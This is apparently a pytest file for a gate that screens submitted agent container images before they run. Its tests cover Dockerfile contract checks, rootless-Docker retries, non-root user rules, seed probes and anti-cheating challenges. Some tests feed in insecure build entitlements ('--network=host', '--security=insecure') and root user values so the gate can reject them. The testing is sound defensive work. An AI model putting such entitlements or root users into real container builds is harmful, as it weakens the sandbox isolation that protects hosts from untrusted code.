    assert result.outcome == ScreeningOutcome.RETRYABLE_INFRA
    assert result.evidence[-1].code == "docker-build-infrastructure"
    assert "No such image" in result.detail


async def test_build_uses_daemon_image_id_resolved_from_unique_tag(
    make_config: Callable[..., ScreenerConfig],
    tmp_path: Path,
) -> None:
    tarball = _valid_tar()
    tar_path = tmp_path / "agent.tar.gz"
    tar_path.write_bytes(tarball)
    calls: list[list[str]] = []
    build_result_id = "sha256:" + "12" * 32
    daemon_image_id = "sha256:" + "34" * 32

    async def run(args: list[str], *, stdin: Any = None, **_: Any) -> tuple[int, str]:
        calls.append(args)
        if args[:2] == ["buildx", "build"] and stdin is not None:
            stdin.read()
            Path(args[args.index("--iidfile") + 1]).write_text(build_result_id)
            return 0, "build completed"
        if args[:4] == ["image", "inspect", "--format", "{{.Id}}"]:
            assert args[-1].startswith(f"ditto-screen/{_AGENT}-")
            return 0, daemon_image_id
        if args[:4] == ["image", "inspect", "--format", "{{.Config.User}}"]:
            assert args[-1] == daemon_image_id
            return 0, "65532:65532"
        if args[:3] == ["image", "inspect", "--format"]:
            assert args[-1] == daemon_image_id
            return 0, ""
        return 0, ""

    gate = _gate_with(make_config(), run, tarball=tarball)
    ok, detail, image_id = await gate._build(
        tar_path=str(tar_path),
        tag=f"ditto-screen/{_AGENT}-{_ATTEMPT}:latest",
    )

    assert ok
    assert detail == ""
    assert image_id == daemon_image_id


async def test_container_contract_failure_is_terminal_reject(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    tarball = _make_tar({"solver.py": b"pass\n"})
    calls: list[list[str]] = []
    gate = _gate_with(make_config(), _ok_run(calls), tarball=tarball)
    async with gate._client:
        result = await _screen(gate, hashlib.sha256(tarball).hexdigest())
    assert result.outcome == ScreeningOutcome.DETERMINISTIC_REJECT
    assert result.detail.startswith(
        "error[SCR-CONTRACT-001]: Dockerfile is missing from the archive root"
    )
    assert "help:" in result.detail
    assert not any(call[0] in {"build", "buildx"} for call in calls)


@pytest.mark.parametrize("entitlement", ["--network=host", "--security=insecure"])
async def test_container_contract_rejects_insecure_build_entitlements(
    make_config: Callable[..., ScreenerConfig], entitlement: str
) -> None:
    tarball = _make_tar(
        {
            "Dockerfile": (
                f'FROM alpine\nRUN {entitlement} echo unsafe\nCMD ["/bin/sh"]\n'
            ).encode(),
            "app.sh": b"#!/bin/sh\n",
        }
    )
    calls: list[list[str]] = []
    gate = _gate_with(make_config(), _ok_run(calls), tarball=tarball)
    async with gate._client:
        result = await _screen(gate, hashlib.sha256(tarball).hexdigest())
    assert result.outcome == ScreeningOutcome.DETERMINISTIC_REJECT
    assert "SCR-CONTRACT-004" in result.detail
    assert not any(call[0] in {"build", "buildx"} for call in calls)


async def test_rootless_executor_policy_fails_closed_before_download(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    tarball = _valid_tar()
    calls: list[list[str]] = []

    async def rootful(args: list[str], **_: Any) -> tuple[int, str]:
        calls.append(args)
        if args[0] == "info":
            return 0, '["name=seccomp,profile=builtin","name=cgroupns"]'
        return 0, ""

    gate = _gate_with(
        make_config(require_rootless_docker=True), rootful, tarball=tarball
    )
    async with gate._client:
        result = await _screen(gate, hashlib.sha256(tarball).hexdigest())
    assert result.outcome == ScreeningOutcome.RETRYABLE_INFRA
    assert result.evidence[-1].code == "executor-isolation-unavailable"
    assert calls[0] == ["info", "--format", "{{json .SecurityOptions}}"]
    assert not any(call[0] in {"build", "buildx", "run"} for call in calls)
    assert not any(call[:2] == ["network", "create"] for call in calls)


async def test_rootless_executor_transient_unavailable_retries_and_succeeds(
    make_config: Callable[..., ScreenerConfig],
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    tarball = _valid_tar()
    calls: list[list[str]] = []
    sleeps: list[float] = []
    run = _ok_run(calls)
    info_attempts = 0

    async def fake_sleep(delay: float) -> None:
        sleeps.append(delay)

    monkeypatch.setattr("ditto_screener.gate.asyncio.sleep", fake_sleep)

    async def waking_rootless(args: list[str], **kwargs: Any) -> tuple[int, str]:
        nonlocal info_attempts
        if args[0] == "info":
            calls.append(args)
            info_attempts += 1
            if info_attempts == 1:
                return (
                    1,
                    'template: :1:7: executing "" at <.SecurityOptions>: '
                    "reflect: indirection through nil pointer to embedded "
                    "struct field Info",
                )
            if info_attempts == 2:
                return 0, ""
            return 0, '["name=seccomp,profile=builtin","name=rootless"]'
        return await run(args, **kwargs)

    gate = _gate_with(
        make_config(require_rootless_docker=True), waking_rootless, tarball=tarball
    )
    async with gate._client:
        first = await _screen(gate, hashlib.sha256(tarball).hexdigest())
        second = await _screen(gate, hashlib.sha256(tarball).hexdigest())
    assert first.passed and second.passed
    assert info_attempts == 3
    assert sleeps == [1.0, 2.0]


async def test_rootless_executor_persistent_unavailable_reaches_terminal_state(
    make_config: Callable[..., ScreenerConfig],
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    tarball = _valid_tar()
    calls: list[list[str]] = []
    sleeps: list[float] = []

    async def fake_sleep(delay: float) -> None:
        sleeps.append(delay)

    monkeypatch.setattr("ditto_screener.gate.asyncio.sleep", fake_sleep)

    async def down(args: list[str], **_: Any) -> tuple[int, str]:
        calls.append(args)
        if args[0] == "info":
            return 1, "Cannot connect to the Docker daemon"
        return 0, ""

    gate = _gate_with(make_config(require_rootless_docker=True), down, tarball=tarball)
    async with gate._client:
        result = await _screen(gate, hashlib.sha256(tarball).hexdigest())
    assert result.outcome == ScreeningOutcome.RETRYABLE_INFRA
    assert result.evidence[-1].code == "executor-isolation-unavailable"
    assert "after 5 attempts" in result.detail
    assert "Cannot connect to the Docker daemon" in result.detail
    assert len(calls) == 5
    assert sleeps == [1.0, 2.0, 4.0, 8.0]
    assert not any(call[0] in {"build", "buildx", "run"} for call in calls)


async def test_rootless_executor_retry_stops_at_lease_margin(
    make_config: Callable[..., ScreenerConfig],
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    tarball = _valid_tar()
    calls: list[list[str]] = []
    sleeps: list[float] = []
    loop = asyncio.get_running_loop()
    tight_deadline = LeaseDeadline(loop.time() + 10.5)

    async def fake_sleep(delay: float) -> None:
        sleeps.append(delay)
        # Advance simulated time against the remaining lease budget.
        tight_deadline.expires_at -= delay

    monkeypatch.setattr("ditto_screener.gate.asyncio.sleep", fake_sleep)

    async def down(args: list[str], **_: Any) -> tuple[int, str]:
        calls.append(args)
        return 1, "daemon still starting"

    gate = _gate_with(make_config(require_rootless_docker=True), down, tarball=tarball)
    async with gate._client:
        result = await _screen(
            gate, hashlib.sha256(tarball).hexdigest(), deadline=tight_deadline
        )
    assert result.outcome == ScreeningOutcome.RETRYABLE_INFRA
    assert result.evidence[-1].code == "lease-budget-exhausted"
    assert len(calls) < 5
    assert sleeps[:2] == [1.0, 2.0]
    assert sleeps[-1] < 4.0


async def test_rootless_executor_pre_probe_lease_exhaustion_uses_operator_code(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    tarball = _valid_tar()
    calls: list[list[str]] = []

    async def down(args: list[str], **_: Any) -> tuple[int, str]:
        calls.append(args)
        return 1, "daemon still starting"

    gate = _gate_with(make_config(require_rootless_docker=True), down, tarball=tarball)
    loop = asyncio.get_running_loop()
    expired_deadline = LeaseDeadline(loop.time() + 1.0)
    async with gate._client:
        result = await _screen(
            gate, hashlib.sha256(tarball).hexdigest(), deadline=expired_deadline
        )
    assert result.outcome == ScreeningOutcome.RETRYABLE_INFRA
    assert result.evidence[-1].code == "lease-budget-exhausted"
    assert calls == []


@pytest.mark.parametrize("alias", ["src/./main.rs", "src//main.rs"])
async def test_container_contract_rejects_noncanonical_member_alias(
    make_config: Callable[..., ScreenerConfig], alias: str
) -> None:
    tarball = _valid_tar(**{alias: b"fn replacement() {}\n"})
    calls: list[list[str]] = []
    gate = _gate_with(make_config(), _ok_run(calls), tarball=tarball)

    async with gate._client:
        result = await _screen(gate, hashlib.sha256(tarball).hexdigest())

    assert result.outcome == ScreeningOutcome.DETERMINISTIC_REJECT
    assert "non-canonical path" in result.detail
    assert not any(call[0] in {"build", "buildx"} for call in calls)


async def test_container_contract_rejects_member_flood_before_build(
    make_config: Callable[..., ScreenerConfig], monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setattr("ditto_screener.gate._MAX_ARCHIVE_MEMBERS", 3)
    monkeypatch.setattr(
        tarfile.TarFile,
        "getmembers",
        lambda _self: pytest.fail("member cap must stream archive headers"),
    )
    tarball = _valid_tar(**{"empty-directory": b""})
    calls: list[list[str]] = []
    gate = _gate_with(make_config(), _ok_run(calls), tarball=tarball)

    async with gate._client:
        result = await _screen(gate, hashlib.sha256(tarball).hexdigest())

    assert _MAX_ARCHIVE_MEMBERS == 20_000
    assert result.outcome == ScreeningOutcome.DETERMINISTIC_REJECT
    assert "too many members" in result.detail
    assert not any(call[0] in {"build", "buildx"} for call in calls)


def test_image_binding_advisory_preserves_an_existing_quarantine_reason() -> None:
    decision = core_decision(
        ScreeningOutcome.QUARANTINE,
        code="source-finding-held",
        summary="source finding requires operator review",
        detail="private policy quarantine pending operator review",
    )
    result = gate_module._with_image_binding_advisory(
        decision, "prebuilt entrypoint requires provenance review"
    )
    assert result.reason_code == "source-finding-held"
    assert result.evidence[-1].code == "image-binding-heuristic"


@pytest.mark.parametrize(
    "outcome",
    [
        ScreeningOutcome.PASS,
        ScreeningOutcome.PASS_INCONCLUSIVE,
        ScreeningOutcome.QUARANTINE,
    ],
)
@pytest.mark.parametrize("record_count", [1, 16])
def test_image_binding_advisory_preserves_the_deciding_reason_and_record(
    outcome: ScreeningOutcome, record_count: int
) -> None:
    reason = "source-review-step-budget-exhausted"
    deciding = PolicyEvidence("source-review", reason, "source review exhausted")
    decision = ScreeningDecision(
        outcome=outcome,
        detail="",
        manifest_digest="ab" * 32,
        reason_code=reason,
        review_audit={"stage": "l1", "reason_code": reason},
        evidence=(
            *(
                PolicyEvidence("prior-audit", f"prior-{i}", "earlier observation")
                for i in range(record_count - 1)
            ),
            deciding,
        ),
    )
    result = gate_module._with_image_binding_advisory(decision, "image needs review")
    assert result.outcome == ScreeningOutcome.QUARANTINE
    assert result.reason_code == reason
    assert result.review_audit == decision.review_audit
    assert deciding in result.evidence
    assert result.evidence[-1].code == "image-binding-heuristic"
    assert len(result.evidence) == min(record_count + 1, 16)
    assert decision.outcome == outcome
    assert decision.evidence[-1] == deciding


async def test_screen_decision_binds_the_claimed_policy_version(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    tarball = _valid_tar()
    gate = _gate_with(make_config(), _ok_run(), tarball=tarball)

    async with gate._client:
        result = await _screen(
            gate,
            hashlib.sha256(tarball).hexdigest(),
            build_only=True,
            policy_version=12,
        )

    assert result.outcome == ScreeningOutcome.PASS
    assert result.policy_version == 12


async def test_build_and_health_failures_are_deterministic(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    tarball = _valid_tar()

    async def build_failure(
        args: list[str], *, stdin: Any = None, **_: Any
    ) -> tuple[int, str]:
        if args[:2] == ["buildx", "build"]:
            if stdin is not None:
                stdin.read()
            return 1, "error[E0432]: unresolved import"
        return 0, ""

    gate = _gate_with(make_config(), build_failure, tarball=tarball)
    async with gate._client:
        result = await _screen(gate, hashlib.sha256(tarball).hexdigest())
    assert result.outcome == ScreeningOutcome.DETERMINISTIC_REJECT
    assert "unresolved import" in result.detail

    async def unhealthy(
        args: list[str], *, stdin: Any = None, **_: Any
    ) -> tuple[int, str]:
        if args[:2] == ["buildx", "build"] and stdin is not None:
            stdin.read()
            _write_iidfile(args)
        if args[:4] == ["image", "inspect", "--format", "{{.Id}}"]:
            return 0, "sha256:" + "34" * 32
        if args[:4] == ["image", "inspect", "--format", "{{.Config.User}}"]:
            return 0, "65532:65532"
        if args[0] == "exec" and any("http://harness:" in arg for arg in args):
            return 1, "HTTP 503"
        return 0, ""

    gate = _gate_with(make_config(run_timeout_seconds=0.05), unhealthy, tarball=tarball)
    async with gate._client:
        result = await _screen(gate, hashlib.sha256(tarball).hexdigest())
    assert result.outcome == ScreeningOutcome.DETERMINISTIC_REJECT
    assert "never healthy" in result.detail


async def test_exited_harness_fails_health_immediately_with_retained_logs(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    """An exited ``--rm`` harness used to burn the full health deadline.

    Keep the stopped container until the gate's normal teardown, so the first
    failed sidecar probe can inspect the lifecycle state and attach its bounded
    logs to the verdict.
    """

    tarball = _valid_tar()
    calls: list[list[str]] = []
    harness_name = (
        "ditto-screen-550e8400-e29b-41d4-a716-446655440000-"
        "7c5df3f9-3ea7-47ba-92d1-1bbcf4c5f300"
    )

    async def exited_harness(
        args: list[str], *, stdin: Any = None, **_: Any
    ) -> tuple[int, str]:
        calls.append(args)
        if args[:2] == ["buildx", "build"] and stdin is not None:
            stdin.read()
            _write_iidfile(args)
        if args[:4] == ["image", "inspect", "--format", "{{.Id}}"]:
            return 0, "sha256:" + "34" * 32
        if args[:4] == ["image", "inspect", "--format", "{{.Config.User}}"]:
            return 0, "65532:65532"
        if args[0] == "exec" and any("http://harness:" in arg for arg in args):
            return 1, "<urlopen error [Errno -3] Try again>"
        if args[:4] == ["container", "inspect", "--format", "{{.State.Status}}"]:
            return 0, "exited"
        if args[:2] == ["logs", harness_name]:
            return 0, "application exited: missing runtime dependency"
        return 0, ""

    gate = _gate_with(
        make_config(run_timeout_seconds=60.0), exited_harness, tarball=tarball
    )
    async with gate._client:
        result = await _screen(gate, hashlib.sha256(tarball).hexdigest())

    assert result.outcome == ScreeningOutcome.DETERMINISTIC_REJECT
    assert "harness exited before its health endpoint became ready" in result.detail
    assert "missing runtime dependency" in result.detail
    assert not any(
        call[0] == "run" and call[-1] == "sha256:" + "34" * 32 and "--rm" in call
        for call in calls
    )


async def test_image_declared_volume_is_rejected_before_runtime(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    tarball = _valid_tar()
    calls: list[list[str]] = []

    async def declared_volume(
        args: list[str], *, stdin: Any = None, **_: Any
    ) -> tuple[int, str]:
        calls.append(args)
        if args[:2] == ["buildx", "build"] and stdin is not None:
            stdin.read()
            _write_iidfile(args)
        if args[:4] == ["image", "inspect", "--format", "{{.Id}}"]:
            return 0, "sha256:" + "34" * 32
        if args[:3] == ["image", "inspect", "--format"]:
            return 0, "declared"
        return 0, ""

    gate = _gate_with(make_config(), declared_volume, tarball=tarball)
    async with gate._client:
        result = await _screen(gate, hashlib.sha256(tarball).hexdigest())
    assert result.outcome == ScreeningOutcome.DETERMINISTIC_REJECT
    assert "declares writable volumes" in result.detail
    assert not any(call[0] == "run" for call in calls)


@pytest.mark.parametrize(
    "image_user",
    [
        "",
        "   ",
        "0",
        "0:0",
        "+0:65532",
        "0:65532",
        "65532:0",
        "root",
        "ROOT",
        "root:65532",
        "65532:root",
        ":65532",
        "65532:",
        "65532:65532:1",
        "user with spaces",
    ],
)
async def test_image_missing_or_root_user_is_rejected_before_runtime(
    make_config: Callable[..., ScreenerConfig],
    image_user: str,
) -> None:
    tarball = _valid_tar()
    calls: list[list[str]] = []

    async def bad_user(
        args: list[str], *, stdin: Any = None, **_: Any
    ) -> tuple[int, str]:
        calls.append(args)
        if args[:2] == ["buildx", "build"] and stdin is not None:
            stdin.read()
            _write_iidfile(args)
        if args[:4] == ["image", "inspect", "--format", "{{.Id}}"]:
            return 0, "sha256:" + "34" * 32
        if args[:4] == ["image", "inspect", "--format", "{{.Config.User}}"]:
            return 0, image_user
        return 0, ""

    gate = _gate_with(make_config(), bad_user, tarball=tarball)
    async with gate._client:
        result = await _screen(gate, hashlib.sha256(tarball).hexdigest())
    assert result.outcome == ScreeningOutcome.DETERMINISTIC_REJECT
    assert "non-root USER" in result.detail
    assert "USER 65532:65532" in result.detail
    assert not any(call[0] == "run" for call in calls)


@pytest.mark.parametrize(
    "image_user",
    [
        "65532:65532",
        "65532",
        "10001:10001",
        "dittobench:dittobench",
        "nonroot:nonroot",
        "appuser",
    ],
)
async def test_image_nonroot_user_passes_and_keeps_runtime_user_override(
    make_config: Callable[..., ScreenerConfig],
    image_user: str,
) -> None:
    tarball = _valid_tar()
    calls: list[list[str]] = []

    async def good_user(
        args: list[str], *, stdin: Any = None, **_: Any
    ) -> tuple[int, str]:
        calls.append(args)
        if args[:2] == ["buildx", "build"] and stdin is not None:
            stdin.read()
            _write_iidfile(args)
        if args[:4] == ["image", "inspect", "--format", "{{.Id}}"]:
            return 0, "sha256:" + "34" * 32
        if args[:4] == ["image", "inspect", "--format", "{{.Config.User}}"]:
            return 0, image_user
        return 0, ""

    gate = _gate_with(make_config(), good_user, tarball=tarball)
    async with gate._client:
        result = await _screen(gate, hashlib.sha256(tarball).hexdigest())
    assert result.outcome == ScreeningOutcome.PASS
    harness_runs = [
        call for call in calls if call[0] == "run" and call[-1] == "sha256:" + "34" * 32
    ]
    assert harness_runs
    assert any(
        "--user" in call and call[call.index("--user") + 1] == "65532:65532"
        for call in harness_runs
    )


async def test_gateway_start_failure_is_retryable_infrastructure(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    tarball = _valid_tar()

    async def no_daemon(
        args: list[str], *, stdin: Any = None, **_: Any
    ) -> tuple[int, str]:
        if args[:2] == ["buildx", "build"] and stdin is not None:
            stdin.read()
            _write_iidfile(args)
        if args[:4] == ["image", "inspect", "--format", "{{.Id}}"]:
            return 0, "sha256:" + "34" * 32
        if args[:4] == ["image", "inspect", "--format", "{{.Config.User}}"]:
            return 0, "65532:65532"
        if args[:2] == ["network", "create"]:
            return 1, "Cannot connect to the Docker daemon"
        return 0, ""

    gate = _gate_with(make_config(), no_daemon, tarball=tarball)
    async with gate._client:
        result = await _screen(gate, hashlib.sha256(tarball).hexdigest())
    assert result.outcome == ScreeningOutcome.RETRYABLE_INFRA
    assert result.detail.startswith("screener error:")


async def test_gateway_certificate_failure_is_retryable_infrastructure(
    make_config: Callable[..., ScreenerConfig], monkeypatch: pytest.MonkeyPatch
) -> None:
    tarball = _valid_tar()
    calls: list[list[str]] = []

    def cert_timeout(_state_dir: str) -> None:
        raise gate_module.subprocess.TimeoutExpired("openssl", 15)

    monkeypatch.setattr(gate_module, "_write_openrouter_shim_certs", cert_timeout)
    gate = _gate_with(make_config(), _ok_run(calls), tarball=tarball)
    async with gate._client:
        result = await _screen(gate, hashlib.sha256(tarball).hexdigest())

    assert result.outcome == ScreeningOutcome.RETRYABLE_INFRA
    assert "openrouter shim certs unavailable" in result.detail
    assert not any(args[:2] == ["network", "create"] for args in calls)


@pytest.mark.parametrize("exit_code", [-15, 137, 143])
async def test_signal_interrupted_build_is_retryable_infrastructure(
    make_config: Callable[..., ScreenerConfig],
    exit_code: int,
) -> None:
    tarball = _valid_tar()

    async def interrupted(
        args: list[str], *, stdin: Any = None, **_: Any
    ) -> tuple[int, str]:
        if args[:2] == ["buildx", "build"]:
            if stdin is not None:
                stdin.read()
            return exit_code, "step 3/9"
        return 0, ""

    gate = _gate_with(make_config(), interrupted, tarball=tarball)
    async with gate._client:
        result = await _screen(gate, hashlib.sha256(tarball).hexdigest())
    assert result.outcome == ScreeningOutcome.RETRYABLE_INFRA
    expected_signal = "SIGTERM" if exit_code < 0 else f"({exit_code})"
    assert expected_signal in result.detail


async def test_failure_diagnostics_are_bounded(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    gate = _gate_with(make_config(), _ok_run(), tarball=_valid_tar())

    async def logs(args: list[str], **_: Any) -> tuple[int, str]:
        if args == ["logs", "harness"]:
            return 0, "harness error body"
        if args == ["logs", "gateway"]:
            return 0, "gateway request log"
        return 0, ""

    gate._run = logs  # type: ignore[method-assign]
    detail = await gate._with_container_logs(
        "health failed",
        harness_container="harness",
        gateway_container="gateway",
    )
    await gate._client.aclose()
    assert "harness error body" in detail
    assert "gateway request log" in detail


async def test_private_challenge_observes_isolated_gateway_dataflow(
    make_config: Callable[..., ScreenerConfig], tmp_path: Path
) -> None:
    gate = _gate_with(make_config(), _ok_run(), tarball=_valid_tar())
    state = tmp_path / "gateway-calls"
    token = "ephemeral-audit-output"

    async def request(*_: Any, **__: Any) -> tuple[int, str]:
        state.write_text("1\n")
        return 0, '{"final_text":"prefix ephemeral-audit-output suffix"}'

    gate._request_from_sidecar = request  # type: ignore[method-assign]
    observation = await gate._run_private_challenge(
        "rotating-control",
        {"case_id": "private-control"},
        5,
        harness_base="http://harness:8080",
        probe_container="probe",
        gateway_response_token=token,
        gateway_state_file=str(state),
    )
    await gate._client.aclose()

    assert observation.ok
    assert observation.gateway_calls == 1
    assert observation.gateway_token_observed
    assert observation.json_keys == ("final_text",)


async def test_private_challenge_keeps_http_body_out_of_failure_code(
    make_config: Callable[..., ScreenerConfig], tmp_path: Path
) -> None:
    gate = _gate_with(make_config(), _ok_run(), tarball=_valid_tar())
    state = tmp_path / "gateway-calls"

    async def rejected(*_: Any, **__: Any) -> tuple[int, str]:
        return 22, "HTTP 422: request body echoed-private-challenge-token"

    gate._request_from_sidecar = rejected  # type: ignore[method-assign]
    observation = await gate._run_private_challenge(
        "v8-behavioral-oracle",
        {"case_id": "private-control"},
        5,
        harness_base="http://harness:8080",
        probe_container="probe",
        gateway_response_token="nonce-token",
        gateway_state_file=str(state),
    )
    await gate._client.aclose()

    assert not observation.ok
    assert observation.error_code == "challenge-http-422"
    assert "echoed-private-challenge-token" not in observation.error_code


async def test_private_challenge_flags_wrong_oracle_answer(
    make_config: Callable[..., ScreenerConfig], tmp_path: Path
) -> None:
    """A table that never makes the round-trip cannot surface the answer token."""
    gate = _gate_with(make_config(), _ok_run(), tarball=_valid_tar())
    state = tmp_path / "gateway-calls"

    async def table(*_: Any, **__: Any) -> tuple[int, str]:
        return 0, '{"final_text":"static precomputed answer"}'

    gate._request_from_sidecar = table  # type: ignore[method-assign]
    observation = await gate._run_private_challenge(
        "v8-behavioral-oracle",
        {"protocol": "gateway_round_trip"},
        5,
        harness_base="http://harness:8080",
        probe_container="probe",
        gateway_response_token="nonce-token",
        oracle_answer="oracle-answer-token",
        gateway_state_file=str(state),
    )
    await gate._client.aclose()

    assert observation.ok
    assert observation.gateway_calls == 0
    assert not observation.oracle_answer_correct


@pytest.mark.parametrize("gateway_calls", [0, 1])
async def test_private_challenge_keeps_a_usable_primary_observation(
    make_config: Callable[..., ScreenerConfig],
    tmp_path: Path,
    gateway_calls: int,
) -> None:
    gate = _gate_with(make_config(), _ok_run(), tarball=_valid_tar())
    state = tmp_path / "gateway-calls"
    state.write_text("1\n" * gateway_calls)

    async def challenge(*_: Any, **__: Any) -> gate_module.ChallengeObservation:
        return gate_module.ChallengeObservation(
            challenge_id="v8-behavioral-oracle",
            ok=True,
            response_digest="ab" * 32,
            elapsed_ms=5,
            gateway_calls=gateway_calls,
        )

    async def unexpected_restart(*_: Any, **__: Any) -> gate_module._StageResult:
        raise AssertionError("a usable primary result must not trigger compatibility")

    gate._run_private_challenge = challenge  # type: ignore[method-assign]
    gate._restart_harness_for_compatibility = unexpected_restart  # type: ignore[method-assign]
    primary = gate_module._AuditRuntime(
        harness_base="http://harness:8080",
        gateway_response_token="nonce",
        oracle_answer="answer",
        gateway_state_file=str(state),
    )

    observation, runtime = await gate._run_private_challenge_with_compatibility(
        "v8-behavioral-oracle",
        {"case_id": "c"},
        5,
        audit_runtime=primary,
        tag="sha256:" + "34" * 32,
        container="harness",
        gateway_container="gateway",
        network="network",
        gateway_state_dir=str(tmp_path),
    )
    await gate._client.aclose()

    assert observation.ok
    assert runtime.provider == "platform"


_USAGE_SAMPLE = (
    "__memory_peak__\n412000000\n__tmpfs__\ntmpfs 524288 12345 511943 3% /tmp\n"
)


def _usage_run(
    calls: list[list[str]], *, sample: str = _USAGE_SAMPLE, exit_code: int = 0
) -> Callable[..., Any]:
    """`_ok_run` that answers the cgroup sample the usage probe reads."""
    ok = _ok_run(calls)

    async def run(
        args: list[str], *, stdin: Any = None, **kwargs: Any
    ) -> tuple[int, str]:
        if args[0] == "exec" and "/bin/sh" in args:
            return exit_code, sample
        return await ok(args, stdin=stdin, **kwargs)

    return run


def _seed_ack_run(calls: list[list[str]], *, body: str) -> Callable[..., Any]:
    """`_ok_run` whose harness answers `/seed` with `body` and HTTP 2xx."""
    ok = _ok_run(calls)

    async def run(
        args: list[str], *, stdin: Any = None, **kwargs: Any
    ) -> tuple[int, str]:
        if args[0] == "exec" and any("/seed" in arg for arg in args):
            return 0, body
        return await ok(args, stdin=stdin, **kwargs)

    return run


def _seed_probe_run(
    calls: list[list[str]],
    *,
    exit_code: int,
    output: str,
    oom: bool = False,
    status: str = "running",
) -> Callable[..., Any]:
    """`_ok_run` whose sidecar `/seed` request fails the way a real one would."""
    ok = _ok_run(calls)

    async def run(
        args: list[str], *, stdin: Any = None, **kwargs: Any
    ) -> tuple[int, str]:
        if args[0] == "exec" and any("/seed" in arg for arg in args):
            return exit_code, output
        if args[:3] == ["container", "inspect", "--format"]:
            return 0, f"{status} {'true' if oom else 'false'}\n"
        return await ok(args, stdin=stdin, **kwargs)

    return run


async def test_seed_probe_off_issues_no_request(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    tarball = _valid_tar()
    calls: list[list[str]] = []
    gate = _gate_with(
        make_config(seed_probe_mode="off"), _ok_run(calls), tarball=tarball
    )
    async with gate._client:
        result = await _screen(gate, hashlib.sha256(tarball).hexdigest())

    assert result.outcome == ScreeningOutcome.PASS
    assert not any("/seed" in arg for call in calls for arg in call)


async def test_seed_probe_enforce_rejects_with_an_actionable_reason(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    tarball = _valid_tar()
    calls: list[list[str]] = []
    gate = _gate_with(
        make_config(seed_probe_mode="enforce"),
        _seed_probe_run(
            calls,
            exit_code=22,
            output='HTTP 500: {"error":"Read-only file system (os error 30)"}',
        ),
        tarball=tarball,
    )
    async with gate._client:
        result = await _screen(gate, hashlib.sha256(tarball).hexdigest())

    assert result.outcome == ScreeningOutcome.DETERMINISTIC_REJECT
    assert "/tmp" in result.detail
    assert any(item.code == "seed-readonly-write" for item in result.evidence)


async def test_seed_probe_reports_the_memory_cap_when_the_container_is_oom_killed(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    tarball = _valid_tar()
    calls: list[list[str]] = []
    gate = _gate_with(
        make_config(seed_probe_mode="enforce"),
        _seed_probe_run(
            calls,
            exit_code=24,
            output="transport request failed",
            oom=True,
            status="exited",
        ),
        tarball=tarball,
    )
    async with gate._client:
        result = await gate.screen(
            agent_id=_AGENT,
            attempt_id=_ATTEMPT,
            bench_version=12,
            miner_hotkey=_MINER,
            sha256=hashlib.sha256(tarball).hexdigest(),
            download_url=_URL,
            sandbox_memory_limit_mib=6144,
        )

    assert result.outcome == ScreeningOutcome.DETERMINISTIC_REJECT
    # The probe ran at the live cap Platform stamped, and the rejection names
    # that cap rather than claiming a parity it does not have.
    harness = next(
        call
        for call in calls
        if "--network-alias" in call
        and call[call.index("--network-alias") + 1] == "harness"
    )
    assert harness[harness.index("--memory") + 1] == "6144m"
    assert "6144 MiB sandbox memory cap" in result.detail
    assert any(item.code == "seed-memory-cap" for item in result.evidence)


async def test_seed_probe_reports_a_harness_exit_before_any_response(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    tarball = _valid_tar()
    calls: list[list[str]] = []
    gate = _gate_with(
        make_config(seed_probe_mode="enforce"),
        _seed_probe_run(
            calls,
            exit_code=24,
            output="transport request failed",
            status="dead",
        ),
        tarball=tarball,
    )
    async with gate._client:
        result = await _screen(gate, hashlib.sha256(tarball).hexdigest())

    assert result.outcome == ScreeningOutcome.DETERMINISTIC_REJECT
    assert any(item.code == "seed-exit" for item in result.evidence)


async def test_envelope_usage_is_recorded_for_a_passing_image(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    tarball = _valid_tar()
    calls: list[list[str]] = []
    gate = _gate_with(make_config(), _usage_run(calls), tarball=tarball)
    async with gate._client:
        result = await _screen(gate, hashlib.sha256(tarball).hexdigest())

    assert result.outcome == ScreeningOutcome.PASS
    usage = next(i for i in result.evidence if i.code == "seed-envelope-usage")
    # A passing image is exactly the case rejections cannot answer: how much of
    # the envelope the fleet actually uses.
    assert "393 MiB" in usage.summary
    assert "2048 MiB" in usage.summary
    assert "12 MiB" in usage.summary


async def test_envelope_usage_is_skipped_when_the_image_has_no_shell(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    tarball = _valid_tar()
    calls: list[list[str]] = []
    gate = _gate_with(
        make_config(),
        _usage_run(calls, sample="exec failed: no /bin/sh", exit_code=126),
        tarball=tarball,
    )
    async with gate._client:
        result = await _screen(gate, hashlib.sha256(tarball).hexdigest())

    assert result.outcome == ScreeningOutcome.PASS
    assert not any(i.code == "seed-envelope-usage" for i in result.evidence)


def test_sandbox_usage_is_unknown_on_an_unreadable_sample() -> None:
    usage = gate_module._parse_sandbox_usage("cat: can't open: No such file")

    assert not usage.known
    assert usage.summary("3g", "512m") == ""


@pytest.mark.parametrize(
    "body,reason",
    [
        ("", "no body"),
        ("not json", "not JSON"),
        ("[]", "not a JSON object"),
        ('{"subjects": 0, "links": 0}', "omitted"),
        ('{"pairs": "1"}', "non-integer"),
        ('{"pairs": 0, "subjects": 0, "links": 0}', "0 loaded pairs"),
    ],
)
async def test_seed_probe_rejects_an_acknowledgement_that_loaded_nothing(
    make_config: Callable[..., ScreenerConfig], body: str, reason: str
) -> None:
    # A 2xx alone proves the route exists, not that the wave was ingested.
    tarball = _valid_tar()
    calls: list[list[str]] = []
    gate = _gate_with(
        make_config(seed_probe_mode="enforce"),
        _seed_ack_run(calls, body=body),
        tarball=tarball,
    )
    async with gate._client:
        result = await _screen(gate, hashlib.sha256(tarball).hexdigest())

    assert result.outcome == ScreeningOutcome.DETERMINISTIC_REJECT
    assert any(item.code == "seed-ack-invalid" for item in result.evidence)
    assert reason in result.detail


